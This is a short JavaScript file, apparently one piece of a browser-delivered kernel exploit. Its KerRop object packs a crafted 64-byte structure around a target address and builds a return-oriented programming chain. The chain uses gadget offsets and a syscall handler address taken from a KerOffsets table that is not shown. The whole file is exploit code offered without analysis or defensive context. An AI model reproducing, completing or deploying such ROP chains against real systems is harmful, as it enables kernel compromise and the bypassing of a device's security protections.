window.KerRop = {
    buildStruct: function(targetAddr) {
        let buffer = new ArrayBuffer(64);
        let view = new DataView(buffer);
        view.setBigUint64(0x00, BigInt(targetAddr), true);
        view.setBigUint64(0x28, 0x01n, true);
        return new Uint8Array(buffer);
    },
    buildChain: function(structAddr) {
        let chain = new ArrayBuffer(48);
        let view = new DataView(chain);
        let offset = 0;
        const push = (val) => { view.setBigUint64(offset, BigInt(val), true); offset += 8; };
        push(KerOffsets.POP_RDI_RET);
        push(structAddr);
        push(0x4141414141414141n);
        push(KerOffsets.POP_RAX_RET);
        push(KerOffsets.SYSCALL_282_HND);
        push(KerOffsets.CALL_RAX_RET);
        return new Uint8Array(chain);
    }
};
